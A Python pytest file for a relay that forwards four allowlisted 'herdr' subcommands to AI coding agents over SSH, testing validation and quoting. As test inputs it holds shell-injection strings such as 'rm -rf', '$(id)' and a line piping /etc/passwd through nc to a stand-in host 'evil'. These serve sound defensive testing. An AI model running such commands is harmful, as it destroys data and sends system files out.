"""Every command this relay can execute passes through one allowlist."""

from __future__ import annotations

import asyncio
import shlex
from types import SimpleNamespace

import pytest

from app.config import (
    ALLOWED_KEYS,
    ALLOWED_SUBCOMMANDS,
    CommandNotAllowed,
    Settings,
    build_remote_command,
    validate_key,
    validate_target,
)
from app.herdr import HerdrClient
from app.ssh_client import CommandResult, SSHHerdrTransport


class RecordingTransport:
    """Records the semantic commands the client asks for."""

    def __init__(self, servers: list[str] | None = None, agents: dict[str, list] | None = None):
        self.calls: list[tuple[str, list[str], str | None]] = []
        self.servers = servers if servers is not None else ["gpu-node-01"]
        self.agents = agents or {
            "gpu-node-01": [
                {
                    "pane_id": "w1:p1",
                    "name": "reviewer",
                    "agent": "claude",
                    "agent_status": "working",
                }
            ]
        }

    def server_labels(self) -> list[str]:
        return list(self.servers)

    async def run(self, subcommand, args, timeout=None, server=None):
        self.calls.append((subcommand, list(args), server))
        if subcommand == "list":
            return CommandResult.ok({"result": {"agents": self.agents.get(server or "", [])}})
        if subcommand == "read":
            return CommandResult.ok({"result": {"read": {"text": "hello\n"}}})
        return CommandResult.ok({"result": {"agent": {"pane_id": args[0], "name": args[0]}}})

    async def close(self):
        return None


def run(coro):
    return asyncio.run(coro)


def test_allowlist_is_exactly_the_four_subcommands():
    assert isinstance(ALLOWED_SUBCOMMANDS, frozenset)
    assert ALLOWED_SUBCOMMANDS == {"list", "read", "prompt", "send-keys"}


@pytest.mark.parametrize(
    "subcommand",
    [
        "run",
        "exec",
        "shell",
        "bash",
        "agent",
        "LIST",
        "Read",
        " list",
        "list; rm -rf ~",
        "prompt --wait",
        "",
        "../read",
    ],
)
def test_disallowed_subcommands_are_rejected(subcommand):
    with pytest.raises(CommandNotAllowed):
        build_remote_command("herdr", subcommand, [])


def test_every_argument_is_shell_quoted_and_survives_round_trip():
    hostile = "$(rm -rf ~); echo pwned `id` && cat /etc/passwd | nc evil 80"
    command = build_remote_command("herdr", "prompt", ["reviewer", hostile])
    tokens = shlex.split(command)
    assert tokens == ["herdr", "agent", "prompt", "reviewer", hostile]


def test_prompt_may_contain_newlines_but_not_nul():
    command = build_remote_command("herdr", "prompt", ["reviewer", "line one\nline two"])
    assert shlex.split(command)[-1] == "line one\nline two"
    with pytest.raises(CommandNotAllowed):
        build_remote_command("herdr", "prompt", ["reviewer", "bad\x00bytes"])


@pytest.mark.parametrize(
    "target",
    [
        "reviewer",
        "codex-2",
        "w1:p2",
        "a",
        "w12:p340",
        "",
        "reviewer ",
        "Reviewer",
        "w1:p2; rm -rf /",
        "$(id)",
        "../etc/passwd",
        "re viewer",
        "a" * 40,
    ],
)
def test_agent_target_validation(target):
    if target in {"reviewer", "codex-2", "w1:p2", "a", "w12:p340"}:
        assert validate_target(target) == target
    else:
        with pytest.raises(CommandNotAllowed):
            validate_target(target)


def test_key_mapping_and_validation():
    assert validate_key("approve") == "enter"
    assert validate_key("Enter") == "enter"
    assert validate_key("cancel") == "esc"
    assert validate_key("escape") == "esc"
    assert validate_key("stop") == "ctrl+c"
    assert validate_key("ctrl-c") == "ctrl+c"
    for bad in ["rm -rf", "enter; rm", "", "up", "y", "ctrl+z"]:
        with pytest.raises(CommandNotAllowed):
            validate_key(bad)
    assert ALLOWED_KEYS == {"enter", "esc", "ctrl+c"}


def test_herdr_client_uses_only_allowlisted_subcommands(settings):
    transport = RecordingTransport()
    client = HerdrClient(transport, settings)

    listing = run(client.list_agents())
    assert listing.agents[0].id == "reviewer"
    assert listing.agents[0].status == "working"
    assert listing.agents[0].server == "gpu-node-01"
    assert listing.servers == ["gpu-node-01"]
    assert listing.servers_ok == {"gpu-node-01"}

    text = run(client.read("w1:p1"))
    assert text == "hello\n"

    run(client.prompt("reviewer", "please continue"))
    key = run(client.send_key("builder", "approve"))
    assert key == "enter"

    assert [call[0] for call in transport.calls] == ["list", "read", "prompt", "send-keys"]
    assert transport.calls[0][2] == "gpu-node-01"
    assert transport.calls[1][1] == [
        "w1:p1",
        "--source",
        "recent-unwrapped",
        "--lines",
        str(settings.herdr_read_lines),
    ]
    assert transport.calls[2][1] == ["reviewer", "please continue"]
    assert transport.calls[3][1] == ["builder", "enter"]


def test_client_rejects_injection_before_the_transport(settings):
    transport = RecordingTransport()
    client = HerdrClient(transport, settings)

    with pytest.raises(CommandNotAllowed):
        run(client.read("w1:p1; rm -rf /"))
    for bad_text in ("", "   "):
        with pytest.raises(ValueError):
            run(client.prompt("reviewer", bad_text))
    with pytest.raises(CommandNotAllowed):
        run(client.send_key("reviewer", "rm -rf"))
    with pytest.raises(ValueError):
        run(client.prompt("reviewer", "x" * (settings.max_prompt_chars + 1)))
    assert transport.calls == []


def test_settings_reject_a_shell_fragment_as_binary():
    with pytest.raises(ValueError):
        Settings(_env_file=None, herdr_bin="herdr; rm -rf /")
    with pytest.raises(ValueError):
        Settings(_env_file=None, herdr_bin="../bin/herdr")


class FakeConnection:
    def __init__(self):
        self.commands: list[str] = []

    async def run(self, command, check=False):
        self.commands.append(command)
        return SimpleNamespace(
            stdout='{"result":{"agents":[]}}', stderr="", exit_status=0
        )

    def close(self):
        return None

    async def wait_closed(self):
        return None


def test_ssh_transport_builds_one_quoted_command_and_rejects_the_rest(tmp_path):
    settings = Settings(
        _env_file=None,
        relay_mode="ssh",
        ssh_host="lab.example",
        sqlite_path=str(tmp_path / "x.db"),
    )
    transport = SSHHerdrTransport(settings)
    fake = FakeConnection()
    transport._conn = fake  # bypass the real SSH handshake for this unit test

    result = run(transport.run("prompt", ["reviewer", "hello; rm -rf /"]))
    assert result.returncode == 0
    assert fake.commands == ["herdr agent prompt reviewer 'hello; rm -rf /'"]

    with pytest.raises(CommandNotAllowed):
        run(transport.run("run", ["ls"]))
    with pytest.raises(CommandNotAllowed):
        run(transport.run("read", ["w1:p1 && curl evil"]))
    assert len(fake.commands) == 1


def test_ssh_transport_reconnects_after_a_failed_command(tmp_path, monkeypatch):
    settings = Settings(
        _env_file=None,
        relay_mode="ssh",
        ssh_host="lab.example",
        sqlite_path=str(tmp_path / "x.db"),
    )
    transport = SSHHerdrTransport(settings)

    class FlakyConnection(FakeConnection):
        async def run(self, command, check=False):
            self.commands.append(command)
            raise OSError("connection reset")

    transport._conn = FlakyConnection()
    reconnected = FakeConnection()

    async def fake_connect():
        transport._conn = reconnected
        return reconnected

    monkeypatch.setattr(transport, "_connect", fake_connect)
    result = run(transport.run("list", []))
    assert result.returncode == 0
    assert reconnected.commands == ["herdr agent list"]
